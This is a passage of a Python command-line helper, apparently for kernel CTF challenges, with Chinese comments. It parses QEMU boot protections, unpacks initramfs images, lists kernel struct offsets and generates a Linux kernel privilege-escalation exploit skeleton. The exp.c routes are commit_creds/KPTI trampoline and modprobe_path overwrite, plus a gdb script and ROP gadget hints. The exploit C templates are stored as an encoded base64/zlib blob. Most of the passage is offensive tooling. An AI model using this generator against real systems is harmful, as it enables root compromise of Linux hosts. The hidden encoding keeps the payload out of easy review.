    "P5DJbTKbJ+tPyNY8VmwszThjvU40b71zydd8nSm3Alp4Jh5ZG39iubOLnOwRthySJYXksB3tVZayUYPHx6mjIYpg3XhUasq4"
    "5pOZ5+Ys7c6eER5Lojts23UTa+XR2DjuUeW5PWhvrL7gKLN4xURAJrJkY5bW3nKHpssoLodsxEW+rFS4SlQ0Nj/PE3DsJ2w4"
    "e7by2zXVZyDZD6wQ40VapX798SwMCemMPSs26FD44wZZuGnt3rJRG3DeGQHEZhUsQGNA5QdEGbuuItP53AZhl0yJWrr0nhR1"
    "XteFdL802oBZNaxoNGcECXk6X+K31+goIIn9CTBXsyT3hH4vXcbVeZZ9ZcXBiC7nzgwfSImSQLeSzzpxLO37V0vAwJRHRpqQ"
    "VgwBztLPorF4L7VGxcdzOjrk1wv577HloeXhKzvV0ZyJyBVMKX00rWNFHRT45FdgZu8AlnR4V03gsDJn3nwKuiQmBfpN4tNY"
    "7GIPpe98N8oukJkHdJfIrptzG7Sx3nmBu4dvQ6VLIPJXobY8R6IdasPvOrsgZLCLE9zkcnlcqp3Pms5yC8dfw4N+IyDIycB/"
    "APy7BQ8="
)
_TEMPLATE_NAMES = ("EXP_C", "KPTI_BODY", "MODPROBE_BODY",
                   "MAIN_KPTI", "MAIN_MODPROBE", "GDB_TMPL")


def _load_templates():
    raw = _zlib.decompress(_b64.b64decode(_TEMPLATE_BLOB)).decode("utf-8")
    parts = raw.split("\n@@SPLIT@@\n")
    if len(parts) != len(_TEMPLATE_NAMES):
        raise HelperError("模板仓损坏：%d 段 != %d" % (len(parts), len(_TEMPLATE_NAMES)))
    return dict(zip(_TEMPLATE_NAMES, parts))


_T = _load_templates()
# ------------------------------------------------------------------ kexploit

EXP_C = _T["EXP_C"]

KPTI_BODY = _T["KPTI_BODY"]

MODPROBE_BODY = _T["MODPROBE_BODY"]

MAIN_KPTI = _T["MAIN_KPTI"]

MAIN_MODPROBE = _T["MAIN_MODPROBE"]

GDB_TMPL = _T["GDB_TMPL"]

GCC_CMD = "gcc -static -pthread -O2 -o exp exp.c"


def kexploit(vmlinux, route, offset, out, dev, port, hooks, sym_over):
    if route not in ("kpti", "modprobe"):
        raise HelperError("--route 只支持 kpti / modprobe，收到: %s" % route)
    if offset is None:
        offset = 0x40
    if offset < 0:
        raise HelperError("--offset 不能为负: %d" % offset)
    port = 1234 if port is None else port
    dev = dev or "/dev/vuln"

    ks = resolve_ksyms(vmlinux, hooks)
    syms = dict(KSYM_DEFAULT)
    for k, v in (sym_over or {}).items():
        if v:
            syms[k] = v
    for k, v in ks.get("symbols", {}).items():
        syms[k] = v

    mapping = {
        "@T_ROUTE@": route,
        "@T_OFF@": "0x%x" % offset,
        "@T_GCC@": GCC_CMD,
        "@T_SRC@": vmlinux or "占位值（未给 --vmlinux）",
        "@T_DEV@": dev,
        "@T_PORT@": str(port),
        "@T_COMMIT@": syms["commit_creds"],
        "@T_PREPARE@": syms["prepare_kernel_cred"],
        "@T_INITCRED@": syms["init_cred"],
        "@T_TRAMP@": syms["swapgs_restore_regs_and_return_to_usermode"],
        "@T_MODPROBE@": syms["modprobe_path"],
    }

    def fill(text):
        # 路线正文里也有 @T_OFF@ 之类的占位（注释里写"填充 @T_OFF@"），
        # 所以必须先填正文、再把整段 C 过一遍，否则嵌套占位会漏替换。
        for k, v in mapping.items():
            text = text.replace(k, v)
        return text

    body = fill(KPTI_BODY if route == "kpti" else MODPROBE_BODY)
    main_body = fill(MAIN_KPTI if route == "kpti" else MAIN_MODPROBE)
    code = fill(EXP_C.replace("@T_ROUTE_BODY@", body).replace("@T_MAIN_BODY@", main_body))

    hook_lines = []
    if hooks:
        for k in ("commit_creds", "prepare_kernel_cred",
                  "swapgs_restore_regs_and_return_to_usermode"):
            hook_lines.append("b *%s   # %s" % (syms[k], KSYM_USE.get(k, "")))
        hook_lines.append("b *%s" % syms["modprobe_path"])
    gdb = (GDB_TMPL
           .replace("@T_VMLINUX@", vmlinux or "./vmlinux")
           .replace("@T_PORT@", str(port))
           .replace("@T_HOOKS@", "\n".join(hook_lines) if hook_lines else
                    "# 未开 --hooks：断点自己加到 b *0x... 上"))

    res = {"route": route, "offset": offset, "device": dev, "port": port, "gcc": GCC_CMD,
           "symbols": syms, "symbol_source": ks, "exp_c": code, "gdb_script": gdb,
           "default_out": "exp.c", "written": None, "gdb_written": None, "next_steps": []}
    if route == "kpti":
        res["next_steps"] = [
            "extract-vmlinux bzImage > vmlinux 后在它上面搜 gadget："
            "ROPgadget --binary vmlinux --only 'pop|ret' | grep 'pop rdi ; ret'",
            "gdb 里 `x/12i KPTI_TRAMPOLINE` 复核 +22 处确实是 iretq 前的位置",
            "oops=panic 开着时一次崩就重启：调试期先用 nokaslr 关地址随机再打",
        ]
    else:
        res["next_steps"] = [
            "先确认 modprobe_path 可写：从 /proc/kallsyms 或 vmlinux 拿地址后人工核对",
            "触发前 `cat /proc/sys/kernel/modprobe` 记原值，触发后再看一次",
            "脚本里 chmod 777 /flag 更稳：直接 cat 可能因权限位失败",
        ]
    if not ks["provided"]:
        res["next_steps"].append("未给 --vmlinux：所有符号是占位值，先解内核再生成")
    if out:
        with open(out, "w", encoding="utf-8", newline="\n") as fh:
            fh.write(code)
        res["written"] = out
        gdb_out = os.path.splitext(out)[0] + ".gdb"
        with open(gdb_out, "w", encoding="utf-8", newline="\n") as fh:
            fh.write(gdb)
        res["gdb_written"] = gdb_out
    return res

# ------------------------------------------------------------------ struct

def struct_query(name, bits):
    key = (name or "").lower()
    if key not in STRUCTS:
        raise HelperError("--name 只支持 %s，收到: %s" % ("/".join(sorted(STRUCTS)), name))
    spec = STRUCTS[key]
    use_bits = 64 if bits is None else bits
    if use_bits not in spec:
        raise HelperError("%s 只给了 64 位布局；其它位宽请用 pahole 现抽" % key)
    rows_raw, sized = spec[use_bits]
    rows = []
    for (f, o, n) in rows_raw:
        rows.append({"field": f, "offset": hx(o) if isinstance(o, int) else "实测确认",
                     "offset_dec": o, "note": n})
    return {"name": key, "bits": use_bits, "rows": rows, "sized": sized,
            "note": spec["note"],
            "verify_cmd": "pahole -C %s vmlinux   # 以目标内核为准" % key}


# ---------------------------------------------------------------- 渲染层

def fmt_boot(r):
    q, c, p = r["qemu"], r["cmdline"], r["protections"]
    out = ["file     : %s" % r["file"],
           "kernel   : %s" % (q["kernel"] or "<缺>"),
           "initrd   : %s" % (q["initrd"] or "<缺>"),
           "cpu      : %s%s" % (q["cpu"] or "<未指定>", "  (KVM)" if q["enable_kvm"] else ""),
           "mem/smp  : %s / %s" % (q["mem"] or "-", q["smp"] or "-"),
           "gdb stub : %s" % ((":" + q["gdb_stub_port"]) if q["gdb_stub_port"] else "<无>"),
           "append   : %s" % (q["append"] or "<缺>"),
           "",
           "保护面   : KASLR=%s  SMEP=%s  SMAP=%s  KPTI=%s"
           % (p["kaslr"], p["smep"], p["smap"], p["kpti"])]
    for s in r["surface"]:
        out.append("  [%s=%s] %s" % (s["group"], s["state"], s["effect"]))
    if r["cpu_note"]:
        out.append("  [cpu] %s" % r["cpu_note"])
    out.append("")
    out.append("原文出处（行号）:")
    for e in r["evidence"]:
        out.append("  L%-4s %-10s %s" % (e["line"], e["param"], e["value"] or ""))
    if r["missing"]:
        out.append("")
        out.append("缺项与后果：")
        for m in r["missing"]:
            out.append("  - %s" % m)
    return "\n".join(out)


def fmt_cpio(r):
    out = ["image   : %s  (%d bytes, sha256 %s)" % (r["image"], r["size"], r["sha256"][:16]),
           "magic   : %s -> 格式 %s (compressed=%s)" % (r["magic"], r["format"], r["compressed"]),
           ""]
    for s in r["steps"]:
        out.append(s["step"])
        out.append("  $ %s" % s["cmd"])
        if s.get("note"):
            out.append("  # %s" % s["note"])
    out.append("")
    out.append("改 /init 之前先过这张清单：")
    for c in r["checklist"]:
        out.append("  [ ] %-16s %s" % (c["item"], c["why"]))
    return "\n".join(out)


def fmt_kexploit(r):
    ks = r["symbol_source"]
    out = ["route   : %s   offset=%s   dev=%s   port=%d"
           % (r["route"], hx(r["offset"]), r["device"], r["port"]),
           "symbols : 来源 %s" % ("vmlinux 符号表" if ks["provided"] else "占位值")]
    for k, v in r["symbols"].items():
        out.append("  %-46s %s" % (k, v))
    for w in ks.get("warnings", []):
        out.append("  [!] %s" % w)
    out.append("gcc     : %s" % r["gcc"])
    if r["written"]:
        out.append("[ok] exp.c   -> %s" % r["written"])
        out.append("[ok] gdb     -> %s" % r["gdb_written"])
    else:
        out.append("--- exp.c ---")
        out.append(r["exp_c"])
    out.append("")
    out.append("下一步：")
    for s in r["next_steps"]:
        out.append("  -> %s" % s)
    return "\n".join(out)


def fmt_struct(r):
    out = ["%s (%d 位)  %s" % (r["name"], r["bits"], r["sized"]),
           "  %-18s %-10s %s" % ("field", "offset", "note")]
    for row in r["rows"]:
        out.append("  %-18s %-10s %s" % (row["field"], row["offset"], row["note"]))
    out.append("")
    out.append("怎么用：%s" % r["note"])
    out.append("复核  ：%s" % r["verify_cmd"])
    return "\n".join(out)

# ---------------------------------------------------------------- selftest

SELFTEST_RUN_SH = """#!/bin/sh
# 题目启动脚本（自测输入，行号即证据）
qemu-system-x86_64 \\
  -m 256M \\
  -kernel ./bzImage \\
  -initrd ./initramfs.cpio.gz \\
  -append "root=/dev/ram rw console=ttyS0 oops=panic panic=1 quiet kaslr" \\
  -cpu kvm64,+smep,+smap \\
  -smp 2 \\
  -nographic \\
  -monitor /dev/null \\
  -s \\
  -drive file=./rootfs.img,format=raw
# 备选：-append "... nokaslr nosmep nosmap nopti"
"""


def run_selftest():
    checks = []

    def ck(name, cond, detail=""):
        checks.append({"check": name, "ok": bool(cond), "detail": detail})

    tmp = os.path.join(os.environ.get("TEMP", "."), "_kern_selftest_run.sh")
    wrote = False
    try:
        with open(tmp, "w", encoding="utf-8", newline="\n") as fh:
            fh.write(SELFTEST_RUN_SH)
        wrote = True
        r = boot_parse(tmp)
        q, p = r["qemu"], r["protections"]
        ck("boot_kernel", q["kernel"] == "./bzImage", q["kernel"])
        ck("boot_initrd", q["initrd"] == "./initramfs.cpio.gz", q["initrd"])
        ck("boot_cpu", q["cpu"] == "kvm64,+smep,+smap", q["cpu"])
        ck("boot_mem", q["mem"] == "256M", q["mem"])
        ck("boot_kaslr_on", p["kaslr"] == "on", p["kaslr"])
        ck("boot_smep_from_cpu", p["smep"] == "on", "-cpu +smep 推断")
        ck("boot_smap_from_cpu", p["smap"] == "on", "-cpu +smap 推断")
        ck("boot_kpti_unknown", p["kpti"] == "unknown", "cmdline 未提 pti -> unknown，不脑补")
        ck("boot_gdb_port", q["gdb_stub_port"] == "1234", "-s -> 1234")
        ck("boot_oops_panic", r["cmdline"]["oops_panic"] is True, "oops=panic")
        ck("boot_quiet", r["cmdline"]["quiet"] is True, "quiet 压制 dmesg 泄露")
        ck("boot_console", r["cmdline"]["console"] == "ttyS0", r["cmdline"]["console"])
        ck("boot_root", r["cmdline"]["root"] == "/dev/ram", r["cmdline"]["root"])
        ck("boot_drive", "./rootfs.img" in (q["drive"] or ""), q["drive"])
        ck("boot_evidence_lines", all(e["line"] for e in r["evidence"]),
           "%d 条参数都带行号" % len(r["evidence"]))
        ck("boot_surface_effect", any("KASLR 开" in s["effect"] for s in r["surface"]),
           "kaslr on 的后果句")
        r2 = boot_parse(tmp, cmdline_only="root=/dev/ram nokaslr nosmep nosmap nopti")
        ck("boot_neg_kaslr", r2["protections"]["kaslr"] == "off", r2["protections"]["kaslr"])
        ck("boot_neg_smep", r2["protections"]["smep"] == "off", r2["protections"]["smep"])
        ck("boot_neg_ret2usr", any("ret2usr" in s["effect"] for s in r2["surface"]),
           "nosmep -> ret2usr 结论")
        ck("boot_neg_kpti", r2["protections"]["kpti"] == "off", r2["protections"]["kpti"])
    finally:
        if wrote:
            try:
                os.remove(tmp)
            except OSError:
                pass

    cases = [(b"\x1f\x8b\x08\x00" + b"\x00" * 32, "gzip", "gunzip"),
             (b"\xfd7zXZ\x00" + b"\x00" * 32, "xz", "xz -dc"),
             (b"BZh9" + b"\x00" * 32, "bzip2", "bzip2 -dc"),
             (b"070701" + b"\x00" * 64, "cpio-newc", None)]
    ok, detail = True, []
    for blob, want_fmt, want_cmd in cases:
        pth = os.path.join(os.environ.get("TEMP", "."), "_kern_selftest.bin")
        try:
            with open(pth, "wb") as fh:
                fh.write(blob)
            cr = cpio_cmd(pth)
            ok = ok and cr["format"] == want_fmt
            joined = " ".join(s["cmd"] for s in cr["steps"])
            if want_cmd:
                ok = ok and want_cmd in joined
            detail.append(cr["format"])
        finally:
            try:
                os.remove(pth)
            except OSError:
                pass
    ck("cpio_formats", ok, ",".join(detail))

    pth = os.path.join(os.environ.get("TEMP", "."), "_kern_selftest_bad.bin")
    try:
        with open(pth, "wb") as fh:
            fh.write(b"NOTACPIOfile" + b"\x00" * 32)
        try:
            cpio_cmd(pth)
            ck("cpio_bad_magic", False, "未知 magic 未报错")
        except HelperError:
            ck("cpio_bad_magic", True, "HelperError -> rc=2")
    finally:
        try:
            os.remove(pth)
        except OSError:
            pass

    blob = _mk_elf_with_syms({"commit_creds": 0xffffffff8106e390,
                              "prepare_kernel_cred": 0xffffffff8106e4f0,
                              "modprobe_path": 0xffffffff8263c4e0})
    pth = os.path.join(os.environ.get("TEMP", "."), "_kern_selftest_vmlinux")
    try:
        with open(pth, "wb") as fh:
            fh.write(blob)
        ks = resolve_ksyms(pth, True)
        ck("ksym_commit", ks["symbols"].get("commit_creds") == "0xffffffff8106e390",
           ks["symbols"].get("commit_creds"))
        ck("ksym_prepare", ks["symbols"].get("prepare_kernel_cred") == "0xffffffff8106e4f0",
           ks["symbols"].get("prepare_kernel_cred"))
        ck("ksym_modprobe", ks["symbols"].get("modprobe_path") == "0xffffffff8263c4e0",
           ks["symbols"].get("modprobe_path"))
        ck("ksym_missing_warn", any("init_cred" in w for w in ks["warnings"]),
           "缺失符号必须给 warning，不许编地址")
        ex = kexploit(pth, "kpti", 0x40, None, "/dev/vuln", 1234, True, None)
        ck("kexploit_commit_in_c", "0xffffffff8106e390UL" in ex["exp_c"], "符号落进 C 源码")
        ck("kexploit_tramp_plus22", "+ 22)" in ex["exp_c"], "trampoline +22 口径")
        ck("kexploit_gcc", ex["gcc"] == "gcc -static -pthread -O2 -o exp exp.c", ex["gcc"])
        ck("kexploit_hooks", "b *0xffffffff8106e390" in ex["gdb_script"], "hooks 断点")
        ck("kexploit_no_placeholder", "@T_" not in ex["exp_c"], "模板占位符已全部替换")
        exm = kexploit(pth, "modprobe", 0x40, None, "/dev/vuln", 1234, False, None)
        ck("kexploit_modprobe_body", "modprobe_route" in exm["exp_c"]
           and "/tmp/dummy" in exm["exp_c"], "未知格式触发")
        ck("kexploit_five_piece", "user_cs" in ex["exp_c"] and "user_ss" in ex["exp_c"]
           and "user_rflags" in ex["exp_c"], "iretq 五件套齐全")
    finally:
        try:
            os.remove(pth)
        except OSError:
            pass

    ok_mono = True
    for name, spec in STRUCTS.items():
        rows = spec[64][0]
        offs = [o for (_f, o, _n) in rows if isinstance(o, int)]
        ok_mono = ok_mono and offs == sorted(offs)
    ck("struct_mono", ok_mono, "所有 int 偏移单调递增")
    mm = {r["field"]: r["offset_dec"] for r in struct_query("msg_msg", 64)["rows"]}
    ck("struct_msg_msg", mm["m_ts"] == 0x18 and mm["next"] == 0x20 and mm["mtext[]"] == 0x30,
       "m_ts=0x18 next=0x20 mtext=0x30")
    sq = {r["field"]: r["offset_dec"] for r in struct_query("seq_operations", 64)["rows"]}
    ck("struct_seq_ops", sq["show"] == 0x18, "show=0x18")
    pb = {r["field"]: r["offset_dec"] for r in struct_query("pipe_buffer", 64)["rows"]}
    ck("struct_pipe_buf", pb["ops"] == 0x10 and pb["flags"] == 0x18, "ops=0x10 flags=0x18")
    ts = {r["field"]: r["offset_dec"] for r in struct_query("tty_struct", 64)["rows"]}
    ck("struct_tty_ops", ts["ops"] == 0x18 and ts["kref"] == 0x04, "ops=0x18 kref=0x04")
    try:
        struct_query("task_struct", 64)
        ck("struct_unknown", False, "未知结构体未报错")
    except HelperError:
        ck("struct_unknown", True, "HelperError")

    failed = sum(1 for c in checks if not c["ok"])
    return {"checks": len(checks), "failed": failed, "items": checks}


def _mk_elf_with_syms(syms: dict) -> bytes:
    """造一个 ELF64 小样本：.symtab/.strtab/.shstrtab，验证符号抽取是真解析而不是硬编码。"""
    names = b"\x00" + b"\x00".join(n.encode() for n in syms) + b"\x00"
    name_off, cur = {}, 1
    for n in syms:
        name_off[n] = cur
        cur += len(n) + 1
    strtab_off = 0x100
    symtab_off = strtab_off + len(names)
    symtab = bytearray(b"\x00" * 24)
    for n, v in syms.items():
        symtab += struct.pack("<IBBHQQ", name_off[n], 0x12, 0, 1, v, 0)
    shstr = b"\x00.symtab\x00.strtab\x00.shstrtab\x00"
    shstr_off = symtab_off + len(symtab)
    shoff = (shstr_off + len(shstr) + 7) & ~7
    img = bytearray(shoff + 4 * 64)
    img[0:4] = b"\x7fELF"
    img[4], img[5], img[6] = 2, 1, 1
    struct.pack_into("<H", img, 0x10, 2)
    struct.pack_into("<H", img, 0x12, 62)
    struct.pack_into("<I", img, 0x14, 1)
    struct.pack_into("<Q", img, 0x18, 0xffffffff81000000)
    struct.pack_into("<Q", img, 0x20, 0)
    struct.pack_into("<Q", img, 0x28, shoff)
    struct.pack_into("<H", img, 0x34, 64)
    struct.pack_into("<H", img, 0x36, 56)
    struct.pack_into("<H", img, 0x38, 0)
    struct.pack_into("<H", img, 0x3A, 64)
    struct.pack_into("<H", img, 0x3C, 4)
    struct.pack_into("<H", img, 0x3E, 3)
    img[strtab_off:strtab_off + len(names)] = names
    img[symtab_off:symtab_off + len(symtab)] = symtab
    img[shstr_off:shstr_off + len(shstr)] = shstr

    def sh(i, name_o, type_, off, size, link, entsize):
        base = shoff + i * 64
        struct.pack_into("<I", img, base + 0, name_o)
        struct.pack_into("<I", img, base + 4, type_)
        struct.pack_into("<Q", img, base + 8, 0)
        struct.pack_into("<Q", img, base + 0x10, 0)
        struct.pack_into("<Q", img, base + 0x18, off)
        struct.pack_into("<Q", img, base + 0x20, size)
        struct.pack_into("<I", img, base + 0x28, link)
        struct.pack_into("<Q", img, base + 0x38, entsize)

    sh(0, 0, 0, 0, 0, 0, 0)
    sh(1, 1, SHT_SYMTAB, symtab_off, len(symtab), 2, 24)
    sh(2, 9, SHT_STRTAB, strtab_off, len(names), 0, 0)
    sh(3, 17, SHT_STRTAB, shstr_off, len(shstr), 0, 0)
    return bytes(img)


# ---------------------------------------------------------------- CLI

def emit_json(obj):
    print(json.dumps(obj, ensure_ascii=False, indent=2))


def cmd_boot(ns):
    r = boot_parse(ns.run, ns.cmdline)
    if ns.json:
        emit_json(r)
        return 0
    print(fmt_boot(r))
    return 0


def cmd_cpio(ns):
    r = cpio_cmd(ns.img)
    if ns.json:
        emit_json(r)
        return 0
    print(fmt_cpio(r))
    return 0


def cmd_kexploit(ns):
    over = {"commit_creds": ns.commit_creds, "prepare_kernel_cred": ns.prepare_kernel_cred,
            "init_cred": ns.init_cred,
            "swapgs_restore_regs_and_return_to_usermode": ns.trampoline,
            "modprobe_path": ns.modprobe}
    r = kexploit(ns.vmlinux, ns.route, ns.offset, ns.out, ns.dev, ns.port, ns.hooks, over)
    if ns.json:
        emit_json(r)
        return 0
    print(fmt_kexploit(r))
    return 0


def cmd_struct(ns):
    r = struct_query(ns.name, ns.bits)
    if ns.json:
        emit_json(r)
        return 0
    print(fmt_struct(r))
    return 0


def cmd_selftest(ns):
    r = run_selftest()
    if ns.json:
        emit_json(r)
        return 0 if r["failed"] == 0 else 1
    for it in r["items"]:
        print("%-4s %-24s %s" % ("ok" if it["ok"] else "FAIL", it["check"], it["detail"]))
    print("checks=%d failed=%d" % (r["checks"], r["failed"]))
    return 0 if r["failed"] == 0 else 1


def main(argv=None):
    for stream in (sys.stdout, sys.stderr):
        try:
            stream.reconfigure(errors="replace")
        except (AttributeError, ValueError):
            pass
    ap = argparse.ArgumentParser(
        prog="helper.py",
        description="pwn-kernel-lpe-basics：启动脚本解析 + cpio 处理 + 内核 exp 骨架 + 结构体偏移",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="示例:\n"
               "  helper.py boot-parse --run ./run.sh --json\n"
               "  helper.py cpio --img ./initramfs.cpio.gz\n"
               "  helper.py kexploit --vmlinux ./vmlinux --route kpti --offset 0x40 --out artifacts/exp.c\n"
               "  helper.py struct --name tty_struct")
    sub = ap.add_subparsers(dest="cmd", required=True)

    p = sub.add_parser("boot-parse", help="解析 run.sh：内核参数/保护面/攻击面变化")
    p.add_argument("--run", default=None, help="run.sh / boot.sh / start.sh 路径")
    p.add_argument("--cmdline", default=None, help="直接给 -append 字符串")
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_boot)

    p = sub.add_parser("cpio", help="initramfs 格式判定 + 解包/重打包命令 + /init 清单")
    p.add_argument("--img", required=True)
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_cpio)

    p = sub.add_parser("kexploit", help="vmlinux 抽符号 + exp.c 骨架 + gcc/gdb 脚本")
    p.add_argument("--vmlinux", default=None)
    p.add_argument("--route", default="kpti", choices=["kpti", "modprobe"])
    p.add_argument("--offset", type=lambda s: int(s, 0), default=None,
                   help="溢出到返回地址（或对象可控字段）的偏移")
    p.add_argument("--dev", default=None, help="漏洞设备节点，默认 /dev/vuln")
    p.add_argument("--port", type=int, default=None, help="gdb stub 端口，默认 1234")
    p.add_argument("--hooks", action="store_true", help="在 gdb 脚本里下 commit_creds 等断点")
    p.add_argument("--commit-creds", default=None)
    p.add_argument("--prepare-kernel-cred", default=None)
    p.add_argument("--init-cred", default=None)
    p.add_argument("--trampoline", default=None,
                   help="swapgs_restore_regs_and_return_to_usermode 地址")
    p.add_argument("--modprobe", default=None, help="modprobe_path 地址")
    p.add_argument("--out", default=None, help="exp.c 落盘路径（同名 .gdb 一起写）")
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_kexploit)

    p = sub.add_parser("struct", help="结构体字段偏移速查")
    p.add_argument("--name", required=True,
                   help="msg_msg|tty_struct|pipe_buffer|seq_operations|sk_buff")
    p.add_argument("--bits", type=int, default=None, choices=[32, 64])
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_struct)

    p = sub.add_parser("selftest", help="内存断言自测")
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_selftest)

    ns = ap.parse_args(argv)
    if getattr(ns, "cmd", None) == "boot-parse" and not ns.run and not ns.cmdline:
        print("[错误] boot-parse 需要 --run 或 --cmdline", file=sys.stderr)
        return 2
    try:
        return ns.func(ns)
    except HelperError as exc:
        print("[错误] %s" % exc, file=sys.stderr)
        return 2


if __name__ == "__main__":
    sys.exit(main())
